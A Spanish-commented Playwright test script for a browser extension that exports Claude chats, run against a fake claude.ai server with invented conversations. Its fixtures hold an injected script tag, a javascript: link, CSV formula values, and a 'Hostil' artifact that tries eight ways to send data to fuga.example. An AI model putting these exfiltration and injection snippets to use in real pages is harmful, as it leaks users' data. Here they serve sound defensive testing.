// Prueba completa en un navegador real, con un claude.ai FALSO en este ordenador y chats inventados.
// Uso: PLAYWRIGHT=/ruta/node_modules/playwright/index.mjs CHROMIUM=/ruta/al/navegador node pruebas/probar.mjs carpeta-salida
import https from 'node:https';
import { execFileSync } from 'node:child_process';
import { mkdtempSync, mkdirSync, readFileSync, writeFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import zlib from 'node:zlib';
import assert from 'node:assert/strict';
const { chromium } = await import(process.env.PLAYWRIGHT);

const RAIZ = path.resolve(import.meta.dirname, '..');
const SAL = path.resolve(process.argv[2]); mkdirSync(SAL, { recursive: true });
const id = (n) => `00000000-0000-4000-9000-${String(n).padStart(12, '0')}`;
const ORG = id(1), PROY = id(2), F1 = id(50), F2 = id(51), F3 = id(52), FROTA = id(53), FGRANDE = id(54), FFUERA = id(55);

const crcT = Array.from({ length: 256 }, (_, n) => { for (let k = 0; k < 8; k++) n = n & 1 ? 0xedb88320 ^ (n >>> 1) : n >>> 1; return n >>> 0; });
const crc = (b) => { let c = ~0; for (const x of b) c = crcT[(c ^ x) & 255] ^ (c >>> 8); return ~c >>> 0; };
const png = (w, h, f) => {
  const t = (n, d) => { const x = Buffer.concat([Buffer.from(n), d]); const l = Buffer.alloc(4), c = Buffer.alloc(4); l.writeUInt32BE(d.length); c.writeUInt32BE(crc(x)); return Buffer.concat([l, x, c]); };
  const cab = Buffer.alloc(13); cab.writeUInt32BE(w, 0); cab.writeUInt32BE(h, 4); cab.set([8, 2], 8);
  const raw = Buffer.alloc((w * 3 + 1) * h);
  for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) raw.set(f(x, y), y * (w * 3 + 1) + 1 + x * 3);
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), t('IHDR', cab), t('IDAT', zlib.deflateSync(raw)), t('IEND', Buffer.alloc(0))]);
};
const FOTO = png(480, 270, (x, y) => [40 + x / 3, 110 + y / 3, 120]);
const FOTO2 = png(300, 300, (x, y) => ((x >> 5) + (y >> 5)) % 2 ? [200, 120, 60] : [245, 235, 220]);
const PDF = Buffer.from('%PDF-1.4\n% archivo inventado\n%%EOF\n');
const GRANDE = Buffer.alloc(50 * 1024 * 1024, 7);

let n = 100;
const men = (sender, content, extra = {}, padre) => ({ uuid: id(n++), sender, content, created_at: '2026-12-20T10:15:00Z', files: [], files_v2: [], attachments: [], parent_message_uuid: padre, ...extra });
const texto = (text, citations) => ({ type: 'text', text, citations });
const m1 = men('human', [texto('¿Qué filtro uso para esta señal? <script>window.MALO=1</script>')], { files_v2: [
  { file_kind: 'image', file_uuid: F1, file_name: 'señal año.png', preview_url: `/api/${ORG}/files/${F1}/preview` },
  { file_kind: 'document', file_uuid: F2, file_name: 'guion práctica.pdf', document_asset: { url: `/api/${ORG}/files/${F2}/document_pdf` } }],
  attachments: [{ file_name: 'datos.csv', file_type: 'csv', extracted_content: 't,v\n0,1\n1,3' }] }, '00000000-0000-4000-8000-000000000000');
const viejo = men('assistant', [texto('RESPUESTA VIEJA que se regeneró')], {}, m1.uuid);
const m2 = men('assistant', [
  { type: 'thinking', thinking: 'Pienso en Butterworth.' },
  texto('Un **Butterworth** de orden 4. Cuesta $5 y luego $10, y la ganancia es $|H(\\omega)| = \\frac{1}{\\sqrt{1+(\\omega/\\omega_c)^{2n}}}$.\n\n$$\\int_0^\\infty e^{-x^2}\\,dx = \\frac{\\sqrt{\\pi}}{2}$$\n\n| Filtro | Orden |\n|---|---|\n| Butterworth | 4 |\n| Notch | 2 |\n\n```python\nprint("![x](https://no-tocar.example/a.png)")\n```\n\n![rastreo](https://rastreador.example/p.png) y [malo](javascript:alert(1))\n\n- uno\n- dos', [{ url: 'https://ejemplo.org/filtros', title: 'Guía de filtros' }]),
  { type: 'tool_use', name: 'artifacts', input: { command: 'create', id: 'a1', type: 'application/vnd.ant.code', language: 'python', title: 'Filtro', content: 'orden = 2\nprint(orden)' } },
  { type: 'tool_result', name: 'artifacts', content: [{ type: 'text', text: 'OK' }] },
], {}, m1.uuid);
const m3 = men('human', [texto('Sube el orden')], { files_v2: [{ file_kind: 'image', file_uuid: FROTA, file_name: 'rota.png', preview_url: `/api/${ORG}/files/${FROTA}/preview` }] }, m2.uuid);
const m4 = men('assistant', [
  { type: 'tool_use', name: 'artifacts', input: { command: 'update', id: 'a1', old_str: 'orden = 2', new_str: 'orden = 4' } },
  { type: 'tool_use', name: 'bash_tool', input: { command: 'ls -la' } },
  { type: 'tool_result', name: 'bash_tool', content: [{ type: 'text', text: 'total 0' }] },
  { type: 'tool_use', name: 'present_files', input: { filepaths: ['/mnt/user-data/outputs/grafica.png', '/mnt/user-data/outputs/notas.md', '/mnt/user-data/outputs/informe.docx'] } },
  { type: 'tool_use', name: 'show_widget', input: { title: 'Esquema', widget_code: '<svg viewBox="0 0 200 60"><rect width="200" height="60" fill="#1f5f5b"/><text x="20" y="36" fill="#fff">Esquema</text></svg>' } },
  texto('Hecho.')], {}, m3.uuid);
const chat = (k, name, ms) => ({ uuid: id(k), name, created_at: '2026-12-20T10:00:00Z', updated_at: `2026-12-2${k % 5}T11:00:00Z`, project_uuid: PROY, project: { uuid: PROY, name: 'Señales' }, chat_messages: ms, current_leaf_message_uuid: ms.at(-1)?.uuid });
const chats = [chat(10, 'Filtros: señal / ruido', [m1, viejo, m2, m3, m4])];
for (let k = 11; k < 72; k++) {
  const a = men('human', [texto(`Pregunta ${k}`)]); const b = men('assistant', [texto('=1+1')], {}, a.uuid);
  chats.push(chat(k, k < 14 ? 'Mismo nombre' : `Chat ${k}`, [a, b]));
}
const fgr = men('human', [texto('Archivo grande')], { files_v2: [{ file_kind: 'document', file_uuid: FGRANDE, file_name: 'grande.bin', document_asset: { url: `/api/${ORG}/files/${FGRANDE}/x` } }, { file_kind: 'image', file_uuid: FFUERA, file_name: 'fuera.png', preview_url: `/api/${ORG}/files/${FFUERA}/preview` }] });
const REACT = `import { useState } from 'react';
import { BarChart, Bar, XAxis, YAxis, ResponsiveContainer } from 'recharts';
import { Heart } from 'lucide-react';
import { Card, CardContent } from '@/components/ui/card';
export default function App() { const [n] = useState<number>(3); return (<div className="p-6 bg-blue-100"><h1 className="text-2xl font-bold flex gap-2"><Heart/> Panel {n}</h1><Card><CardContent><div style={{height:220}}><ResponsiveContainer><BarChart data={[{a:'x',v:3},{a:'y',v:7}]}><XAxis dataKey="a"/><YAxis/><Bar dataKey="v" fill="#0f766e"/></BarChart></ResponsiveContainer></div></CardContent></Card></div>); }`;
const HTML = `<!DOCTYPE html><html><head><script src="https://cdnjs.cloudflare.com/ajax/libs/Chart.js/4.4.1/chart.umd.min.js"></script><link href="https://fonts.googleapis.com/css2?family=Inter" rel="stylesheet"><style>body{font-family:Inter,sans-serif;padding:20px}.x{opacity:0;animation:a .5s forwards}@keyframes a{to{opacity:1}}</style></head><body><h2 class="x">Consumo &amp; coste</h2><button @click="x" onclick="y()">Ver</button><canvas id="g" height="90"></canvas><script>new Chart(document.getElementById('g'),{type:'line',data:{labels:['a','b','c'],datasets:[{label:'kWh',data:[3,9,4],borderColor:'#c2410c'}]}});</script></body></html>`;
const HOSTIL = `<html><body><p>Hola</p><script>for (const f of [() => fetch('https://fuga.example/?d=1'), () => { new Image().src='https://fuga.example/i.png'; }, () => navigator.sendBeacon('https://fuga.example/b','x'), () => new WebSocket('wss://fuga.example'), () => { location.href='https://fuga.example/nav'; }, () => { top.location='https://fuga.example/top'; }, () => window.open('https://fuga.example/v'), () => { new RTCPeerConnection(); }]) { try { const r=f(); r?.catch?.(()=>{}); } catch {} }</script></body></html>`;
const LARGO = '<html><body>' + Array.from({ length: 90 }, (_, i) => `<p>Línea ${i + 1} de un documento largo</p>`).join('') + '</body></html>';
const art = (id, type, title, content) => ({ type: 'tool_use', name: 'artifacts', input: { command: 'create', id, type, title, content } });
const d1 = men('human', [texto('Dibuja cosas')]);
const dibujos = chat(91, 'Dibujos', [d1, men('assistant', [
  art('r', 'application/vnd.ant.react', 'Panel React', REACT), art('h', 'text/html', 'Gráfica HTML', HTML),
  art('m', 'application/vnd.ant.mermaid', 'Diagrama', 'flowchart LR\n A[Señal] --> B{Filtro}\n B -->|sí| C[Salida limpia]'),
  art('s', 'image/svg+xml', 'Dibujo SVG', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 300 100"><circle cx="50" cy="50" r="40" fill="teal"/><text x="110" y="55">Círculo</text></svg>'),
  art('l', 'text/html', 'Documento largo', LARGO), art('x', 'application/vnd.ant.react', 'Roto', 'export default function( {'),
  art('z', 'text/html', 'Hostil', HOSTIL),
  art('d', 'text/markdown', 'Informe', '# Informe\n\nTexto con **negrita**.'),
  { type: 'tool_use', name: 'visualize:show_widget', input: { title: 'esquema_celular', widget_code: '<svg width="100%" viewBox="0 0 680 120"><g class="c-teal"><rect x="40" y="30" width="200" height="56" rx="8"/><text class="th" x="140" y="58" text-anchor="middle">Núcleo</text></g></svg>' } },
  { type: 'tool_use', name: 'weather_display_v0', input: {} }, texto('Listo.')], {}, d1.uuid)]);
dibujos.project = null; delete dibujos.project_uuid;
const especial = chat(90, 'Grande', [fgr]); especial.project = null; delete especial.project_uuid;

const pedidos = []; let limite = 1, sinV2 = false;
const dir = mkdtempSync(path.join(tmpdir(), 'exp-'));
execFileSync('openssl', ['req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', `${dir}/k`, '-out', `${dir}/c`, '-days', '2', '-subj', '/CN=claude.ai'], { stdio: 'ignore' });
const srv = https.createServer({ key: readFileSync(`${dir}/k`), cert: readFileSync(`${dir}/c`) }, (q, r) => {
  const host = q.headers.host; const u = new URL(q.url, `https://${host}`);
  pedidos.push({ host, metodo: q.method, ruta: u.pathname + u.search });
  const js = (d, s = 200) => { r.writeHead(s, { 'content-type': 'application/json' }); r.end(JSON.stringify(d)); };
  const bin = (d, t) => { r.writeHead(200, { 'content-type': t }); r.end(d); };
  if (host !== 'claude.ai') return bin(FOTO, 'image/png');
  const p = u.pathname; let m;
  if (!p.startsWith('/api/')) { r.writeHead(200, { 'content-type': 'text/html', 'set-cookie': `lastActiveOrg=${ORG}; Path=/; Secure`, 'content-security-policy': "default-src 'self'; script-src 'none'" }); return r.end('<!doctype html><title>Claude falso</title><h1>Claude falso</h1>'); }
  if (p === `/api/organizations/${ORG}/projects`) return js([{ uuid: PROY, name: 'Señales' }]);
  if (p === `/api/organizations/${ORG}/projects/${PROY}`) return js({ uuid: PROY, name: 'Señales', description: 'Asignatura', prompt_template: 'Responde en español.' });
  if (p.endsWith('/conversations_v2')) { const o = +u.searchParams.get('offset'), l = +u.searchParams.get('limit'); return js({ data: chats.slice(o, o + l).map(({ chat_messages, ...c }) => c), pagination: { has_more: o + l < chats.length } }); }
  const cabezas = [...chats, especial, dibujos].map(({ chat_messages, ...c }) => c);
  if (p.endsWith('/chat_conversations_v2')) { if (sinV2) return js({}, 404); const o = +u.searchParams.get('offset'); return js({ data: cabezas.slice(o, o + 30) }); } // da menos de lo pedido y no dice si hay más
  if (p.endsWith('/chat_conversations')) return js(cabezas);
  if (p.endsWith('/docs')) return js([{ uuid: id(60), file_name: 'temario.md', content: '# Temario' }]);
  if (p.endsWith(`/projects/${PROY}/files`)) return js([{ file_uuid: F3, file_name: 'plano.png', file_kind: 'image', preview_url: `/api/${ORG}/files/${F3}/preview` }]);
  if ((m = p.match(/chat_conversations\/([^/]+)$/))) {
    if (m[1] === id(15) && limite-- > 0) return js({}, 429);
    if (m[1] === id(16)) return js({}, 404);
    const c = [...chats, especial, dibujos].find((x) => x.uuid === m[1]); return c ? js(c) : js({}, 404);
  }
  if (p.includes('/wiggle/download-file')) { const f = u.searchParams.get('path'); return f.endsWith('.png') ? bin(FOTO2, 'image/png') : f.endsWith('.md') ? bin('# Notas finales\n\nTexto **real**.', 'text/plain') : bin(PDF, 'application/octet-stream'); }
  if (p.includes(FROTA)) return js({}, 404);
  if (p.includes(FFUERA)) { r.writeHead(302, { location: 'https://otro-servidor.example/foto.png' }); return r.end(); }
  if (p.includes(FGRANDE)) return bin(GRANDE, 'application/octet-stream');
  if (p.includes(F1)) return bin(FOTO, 'image/png');
  if (p.includes(F3)) return bin(FOTO2, 'image/png');
  if (p.includes(F2)) return bin(PDF, 'application/pdf');
  return js({}, 404);
});
await new Promise((r) => srv.listen(0, '127.0.0.1', r));
const puerto = srv.address().port;

const ctx = await chromium.launchPersistentContext(path.join(dir, 'perfil'), {
  executablePath: process.env.CHROMIUM, headless: false, acceptDownloads: true, viewport: { width: 1180, height: 820 }, ignoreHTTPSErrors: true,
  args: ['--headless=new', `--disable-extensions-except=${RAIZ}`, `--load-extension=${RAIZ}`, `--host-resolver-rules=MAP * 127.0.0.1:${puerto}`, '--ignore-certificate-errors'],
});
let hechas = 0; const ok = (t) => { hechas++; console.log('  ✓', t); };
const errores = [];
const abrirDesde = async (url) => {
  const pag = await ctx.newPage(); await pag.goto(url);
  await pag.waitForTimeout(500);
  const nueva = ctx.waitForEvent('page');
  await pag.mouse.click(1180 - 50, 820 - 32); // botón de la extensión
  const e = await nueva; e.on('pageerror', (x) => errores.push(String(x)));
  await e.waitForSelector('#opciones:not([hidden])', { timeout: 15000 });
  await e.evaluate(() => { window.print = () => { window.impreso = (window.impreso || 0) + 1; window.html = document.getElementById('doc').innerHTML; window.tituloPdf = document.title; }; });
  return { pag, e };
};
const poner = (e, o) => e.evaluate((o) => { const f = document.getElementById('opciones'); for (const [k, v] of Object.entries(o)) { const x = f.elements[k]; if (typeof v === 'boolean') x.checked = v; else x.value = v; } f.dispatchEvent(new Event('change')); }, o);
const exportar = async (e, bajadas = 1) => {
  const d = []; const oir = (x) => d.push(x); e.on('download', oir);
  await e.click('#exportar');
  await e.waitForFunction(() => document.getElementById('cancelar').hidden && document.getElementById('estado').textContent, null, { timeout: 120000 });
  for (let i = 0; i < 50 && d.length < bajadas; i++) await e.waitForTimeout(100);
  e.off('download', oir); assert.equal(d.length, bajadas, await e.textContent('#estado'));
  const r = []; for (const x of d) { const f = path.join(SAL, x.suggestedFilename()); await x.saveAs(f); r.push(f); }
  return { archivos: r, estado: await e.textContent('#estado'), fallos: await e.$$eval('#fallos li', (l) => l.map((x) => x.textContent)) };
};
const abrirZip = (f) => { const d = f.replace(/\.zip$/, '') + '-abierto'; execFileSync('ditto', ['-x', '-k', f, d]); execFileSync('unzip', ['-tq', f]); return d; };

try {
  console.log('Chat suelto');
  const { e } = await abrirDesde(`https://claude.ai/chat/${id(10)}`);
  assert.equal(await e.locator('#filas li').count(), 4); ok('lista los 4 mensajes visibles, sin la respuesta regenerada');
  await e.screenshot({ path: `${SAL}/pantalla-chat.png` });

  await poner(e, { formato: 'html', archivos: false });
  let r = await exportar(e); let h = readFileSync(r.archivos[0], 'utf8');
  assert(h.includes(FOTO.toString('base64')) && h.includes(FOTO2.toString('base64'))); ok('HTML: las dos fotos van incrustadas, idénticas');
  assert(!/<script/i.test(h) && !h.includes('javascript:') && !/<img[^>]+src="http/.test(h)); ok('HTML: sin scripts ni imágenes de otras webs');
  assert(h.includes('<math') && h.includes('$5 y luego $10')); ok('HTML: fórmulas bien y el dinero intacto');
  assert(h.includes('orden = 4') && !h.includes('orden = 2') && !h.includes('RESPUESTA VIEJA') && h.includes('Notas finales')); ok('HTML: artefacto en su versión final y documento creado');
  assert((await e.textContent('#estado')).includes('Comprobado: 4 mensajes, 2 fotos')); ok('la extensión confirma lo que ha guardado');
  assert(!h.includes('Pienso en Butterworth') && !h.includes('ls -la')); ok('HTML: razonamiento y herramientas fuera si no se piden');
  assert.deepEqual(r.fallos.length, 1); assert(r.fallos[0].includes('rota.png') && h.includes('Foto no disponible: rota.png')); ok('la foto que no se puede leer se avisa, no se calla');

  await poner(e, { formato: 'md', archivos: false, pensamiento: true, pasos: true, fotosMarkdown: 'dentro' });
  r = await exportar(e); let t = readFileSync(r.archivos[0], 'utf8');
  assert(t.includes(`](data:image/png;base64,${FOTO.toString('base64')})`) && t.includes('Pienso en Butterworth') && t.includes('ls -la')); ok('Markdown: foto incrustada, razonamiento y herramientas');
  assert(t.includes('print("![x](https://no-tocar.example/a.png)")') && t.includes('[rastreo](https://rastreador') && !t.includes('![rastreo]')); ok('Markdown: imagen externa como enlace, código intacto');

  await poner(e, { formato: 'md', archivos: true, fotosMarkdown: 'carpeta' });
  r = await exportar(e); let z = abrirZip(r.archivos[0]);
  assert(existsSync(`${z}/fotos/foto-01.png`) && readFileSync(`${z}/fotos/foto-01.png`).equals(FOTO) && readFileSync(`${z}/archivos/guion práctica.pdf`).equals(PDF) && existsSync(`${z}/archivos/informe.docx`)); ok('Markdown con carpeta: fotos y archivos idénticos en el ZIP');

  t = readFileSync(`${z}/Filtros señal ruido.md`, 'utf8');
  assert(t.includes('![Foto 1: señal año.png](fotos/foto-01.png)') && t.includes('Foto no disponible: rota.png') && t.includes('![Foto 3: grafica.png](fotos/foto-03.png)') && existsSync(`${z}/fotos/foto-03.png`)); ok('fotos numeradas en orden; si falta una, las demás conservan su número');
  await e.click('#rapidos button:has-text("Solo tú")');
  await poner(e, { formato: 'txt', fotos: false, archivos: false });
  r = await exportar(e); t = readFileSync(r.archivos[0], 'utf8');
  assert(t.includes('Sube el orden') && !t.includes('Hecho.')); ok('Texto: solo tus mensajes');
  await e.click('#rapidos button:has-text("Todos")');

  await poner(e, { formato: 'pdf', fotos: true, archivos: true, pensamiento: false, pasos: false });
  r = await exportar(e, 1);
  assert(r.archivos[0].endsWith('- archivos.zip')); assert.equal(await e.evaluate(() => window.impreso), 1);
  assert.equal(await e.evaluate(() => window.tituloPdf), 'Filtros señal ruido'); ok('PDF: imprime una vez, con su nombre, y los adjuntos en un ZIP aparte');
  // PDF de verdad, con el mismo documento que se imprime
  for (const oscuro of [false, true]) {
    await poner(e, { archivos: false, oscuro });
    await e.evaluate(() => { window.print = () => { window.html = document.getElementById('doc').innerHTML; window.css = document.getElementById('estilo-doc').textContent; }; });
    await exportar(e, 0);
    await e.evaluate(() => { document.getElementById('doc').innerHTML = window.html; document.getElementById('estilo-doc').textContent = window.css; });
    await e.pdf({ path: `${SAL}/chat${oscuro ? '-oscuro' : ''}.pdf`, preferCSSPageSize: true, printBackground: true });
    await e.evaluate(() => { document.getElementById('doc').replaceChildren(); document.getElementById('estilo-doc').textContent = ''; });
  }
  ok('PDF: generado en claro y oscuro');
  await poner(e, { oscuro: false });

  console.log('Proyecto');
  await e.click('#volver'); await e.waitForSelector('text=Proyecto con 62 chats'); ok('desde un chat se abre su proyecto: 62 chats, en 2 páginas');
  await e.screenshot({ path: `${SAL}/pantalla-proyecto.png` });
  await poner(e, { formato: 'md', archivos: true, contexto: true, fotosMarkdown: 'dentro', unir: 'no' });
  r = await exportar(e); z = abrirZip(r.archivos[0]);
  const nombres = execFileSync('ls', [z], { encoding: 'utf8' }).trim().split('\n');
  assert.equal(nombres.filter((x) => x.endsWith('.md')).length, 61); assert(nombres.includes('Mismo nombre (2).md') && nombres.includes('Mismo nombre (3).md')); ok('ZIP: 61 chats, los de igual nombre no se pisan');
  assert.equal(r.fallos.length, 2); assert(r.fallos.some((x) => x.includes('Chat 16'))); ok('el chat que falla se avisa y el resto sigue');
  assert(!r.fallos.some((x) => x.includes('Chat 15'))); ok('si Claude pide ir más despacio, espera y lo consigue');
  assert(readFileSync(`${z}/proyecto/Instrucciones.md`, 'utf8').includes('Responde en español.') && existsSync(`${z}/proyecto/temario.md`) && readFileSync(`${z}/proyecto/plano.png`).equals(FOTO2)); ok('ZIP: instrucciones y archivos del proyecto');

  await poner(e, { fotosMarkdown: 'carpeta', contexto: false });
  r = await exportar(e); z = abrirZip(r.archivos[0]);
  t = readFileSync(`${z}/Filtros señal ruido.md`, 'utf8');
  const enlaces = [...t.matchAll(/\]\((fotos\/[^)]+)\)/g)].map((x) => decodeURIComponent(x[1]));
  assert(enlaces.length >= 2 && enlaces.every((x) => x.startsWith('fotos/Filtros señal ruido/') && existsSync(`${z}/${x}`))); ok('proyecto: una carpeta de fotos por chat y todos los enlaces llevan a su foto');
  await e.fill('#buscar', 'filtros'); await e.click('#rapidos button:has-text("Todos")'); await e.fill('#buscar', '');
  await e.click('#rapidos button:has-text("Ninguno")'); await e.click('#filas li:has-text("Chat 20")'); await e.click('#filas li:has-text("Chat 21")');
  await poner(e, { formato: 'csv', contexto: false, unir: 'si' });
  r = await exportar(e); t = readFileSync(r.archivos[0], 'utf8'); assert(t.includes(`"'=1+1"`) && t.trim().split('\r\n').length === 5); ok('CSV: sin fórmulas ejecutables');
  await poner(e, { formato: 'json' }); r = await exportar(e); assert.equal(JSON.parse(readFileSync(r.archivos[0], 'utf8')).chats.length, 2); ok('JSON válido con los 2 chats elegidos');

  console.log('Todos los chats');
  await e.click('#todos'); await e.waitForSelector('text=64 chats. Marca');
  const vistos = () => e.$$eval('#filas li:not([hidden])', (l) => l.length);
  assert.equal(await e.locator('#filas input:checked').count(), 0); assert(await e.locator('#exportar').isDisabled()); ok('lista los 64 chats de la cuenta, sin marcar ninguno');
  await e.selectOption('#filtro', 'sueltos'); assert.equal(await vistos(), 2);
  await e.selectOption('#filtro', { label: 'Señales' }); assert.equal(await vistos(), 62); ok('filtra los que no son de un proyecto y los de uno concreto');
  await e.selectOption('#filtro', ''); await e.fill('#buscar', 'dibuj'); assert.equal(await vistos(), 1); await e.click('#filas li:not([hidden]) label');
  await e.fill('#buscar', 'nada de nada'); assert.equal(await vistos(), 0); assert((await e.textContent('#vacio')).includes('No hay nada'));
  await e.fill('#buscar', ''); assert.equal(await e.textContent('#exportar'), 'Exportar 1 chat'); ok('busca por título y lo marcado se mantiene al cambiar la búsqueda');
  await e.screenshot({ path: `${SAL}/pantalla-todos.png` });
  await poner(e, { formato: 'txt', fotos: false, artefactos: false, archivos: false, unir: 'no' });
  r = await exportar(e); assert.equal(path.basename(r.archivos[0]), 'Dibujos.txt'); ok('un chat suelto se guarda con su nombre');
  await e.fill('#buscar', 'senal'); await e.click('#rapidos button:has-text("Todos")'); assert.equal(await e.textContent('#exportar'), 'Exportar 63 chats');
  await e.click('#rapidos button:has-text("Ninguno")'); await e.fill('#buscar', 'chat 20'); await e.click('#filas li:not([hidden]) label'); await e.fill('#buscar', '');
  await e.selectOption('#filtro', 'marcados'); assert.equal(await vistos(), 2);
  r = await exportar(e); z = abrirZip(r.archivos[0]); assert.equal(path.basename(r.archivos[0]), 'Chats de Claude.zip');
  assert.deepEqual(execFileSync('ls', [z], { encoding: 'utf8' }).trim().split('\n').sort(), ['Chat 20.txt', 'Dibujos.txt']); ok('mezcla un chat de proyecto y uno suelto en el mismo ZIP');
  await poner(e, { fotos: true, artefactos: true, archivos: true });
  sinV2 = true;
  const w = await abrirDesde('https://claude.ai/new'); assert((await w.e.textContent('#detalle')).startsWith('64 chats')); ok('desde el inicio de Claude, y con la dirección de reserva, salen los mismos');
  await w.e.click('#proyectos'); await w.e.click('#filas button:has-text("Señales")'); await w.e.waitForSelector('text=Proyecto con 62 chats'); ok('desde ahí también se elige un proyecto entero');

  console.log('Artefactos');
  const v = await abrirDesde(`https://claude.ai/chat/${id(91)}`);
  await poner(v.e, { formato: 'html', codigoVisual: false });
  r = await exportar(v.e); h = readFileSync(r.archivos[0], 'utf8');
  const pngs = [...h.matchAll(/<h4>([^<]*)<\/h4><img src="data:image\/png;base64,([^"]+)"/g)];
  pngs.forEach(([, t, b]) => writeFileSync(`${SAL}/artefacto-${t}.png`, Buffer.from(b, 'base64')));
  assert.deepEqual(pngs.map((x) => x[1]).filter((x) => x !== 'Hostil').sort(), ['Dibujo SVG', 'Diagrama', 'Documento largo', 'Gráfica HTML', 'Panel React', 'esquema celular'].sort()); ok('React, HTML, Mermaid, SVG y gráficos del chat salen como imagen');
  assert(!h.includes('BarChart') && !h.includes('new Chart') && !h.includes('flowchart') && h.includes('<strong>negrita</strong>')); ok('sin código a la vista, y el documento con su formato');
  console.log('    avisos:', r.fallos); assert(r.fallos.every((x) => /Roto|Hostil/.test(x)) && r.fallos.some((x) => x.includes('Roto')) && h.includes('weather')); ok('el artefacto roto se avisa y va como código');
  await poner(v.e, { formato: 'md', fotosMarkdown: 'carpeta' });
  r = await exportar(v.e); z = abrirZip(r.archivos[0]); t = readFileSync(`${z}/Dibujos.md`, 'utf8');
  assert(existsSync(`${z}/fotos/Panel React.png`) && !t.includes('base64') && t.length < 7000);
  writeFileSync(`${SAL}/ejemplo.md`, t);
  for (const x of ['Señal · Filtro', 'kWh: a = 3, b = 9, c = 4', 'Panel 3', 'Círculo', 'Núcleo', 'Línea 90 de']) assert(t.includes(x), x);
  assert(!/> 0$/m.test(t)); ok(`Markdown: texto limpio (${t.length} letras) y las imágenes en su carpeta`);
  await poner(v.e, { formato: 'pdf' });
  await v.e.evaluate(() => { window.print = () => { window.html = document.getElementById('doc').innerHTML; window.css = document.getElementById('estilo-doc').textContent; }; });
  await exportar(v.e, 0);
  await v.e.evaluate(() => { document.getElementById('doc').innerHTML = window.html; document.getElementById('estilo-doc').textContent = window.css; });
  await v.e.pdf({ path: `${SAL}/artefactos.pdf`, preferCSSPageSize: true, printBackground: true }); ok('PDF con artefactos generado');
  console.log('    servidores contactados:', [...new Set(pedidos.map((p) => p.host))].join(', '));
  assert(!pedidos.some((p) => /fuga|cdnjs|googleapis\.com$/.test(p.host) && !/^update/.test(p.host))); ok('un artefacto que intenta conectarse de 8 formas no lo consigue');

  console.log('Privacidad');
  const g = await abrirDesde(`https://claude.ai/chat/${id(90)}`);
  await poner(g.e, { formato: 'json', archivos: true });
  r = await exportar(g.e); z = abrirZip(r.archivos[0]);
  assert(readFileSync(`${z}/archivos/grande.bin`).equals(GRANDE)); ok('archivo de 50 MB, idéntico');
  assert(r.fallos.some((x) => x.includes('fuera.png'))); ok('una redirección a otro servidor se rechaza');
  const intentos = await e.evaluate(async () => {
    const res = {};
    for (const [k, f] of Object.entries({
      claude: () => fetch('https://claude.ai/api/x'), otro: () => fetch('https://otro.example/x', { method: 'POST', body: 'x', mode: 'no-cors' }),
      foto: () => new Promise((si, no) => { const i = new Image(); i.onload = si; i.onerror = no; i.src = 'https://otro.example/foto.png'; }),
      socket: () => new Promise((si, no) => { const w = new WebSocket('wss://otro.example'); w.onopen = si; w.onerror = no; }),
    })) try { await f(); res[k] = 'SALE'; } catch { res[k] = 'bloqueado'; }
    return res;
  });
  assert.deepEqual(new Set(Object.values(intentos)), new Set(['bloqueado'])); ok('la página de exportación no puede conectarse a nada aunque lo intente');
  const api = pedidos.filter((p) => p.ruta.startsWith('/api/'));
  const ajenos = [...new Set(pedidos.map((p) => p.host))].filter((h) => h !== 'claude.ai');
  console.log('    servidores contactados por todo el navegador:', ['claude.ai', ...ajenos].join(', '));
  assert(!ajenos.some((h) => /example/.test(h))); assert(api.every((p) => p.metodo === 'GET')); ok(`${api.length} lecturas, todas GET y todas a claude.ai`);
  assert.deepEqual(errores, []); ok('sin errores en la página');
  console.log(`\n${hechas} comprobaciones correctas`);
} finally { await ctx.close(); srv.close(); }
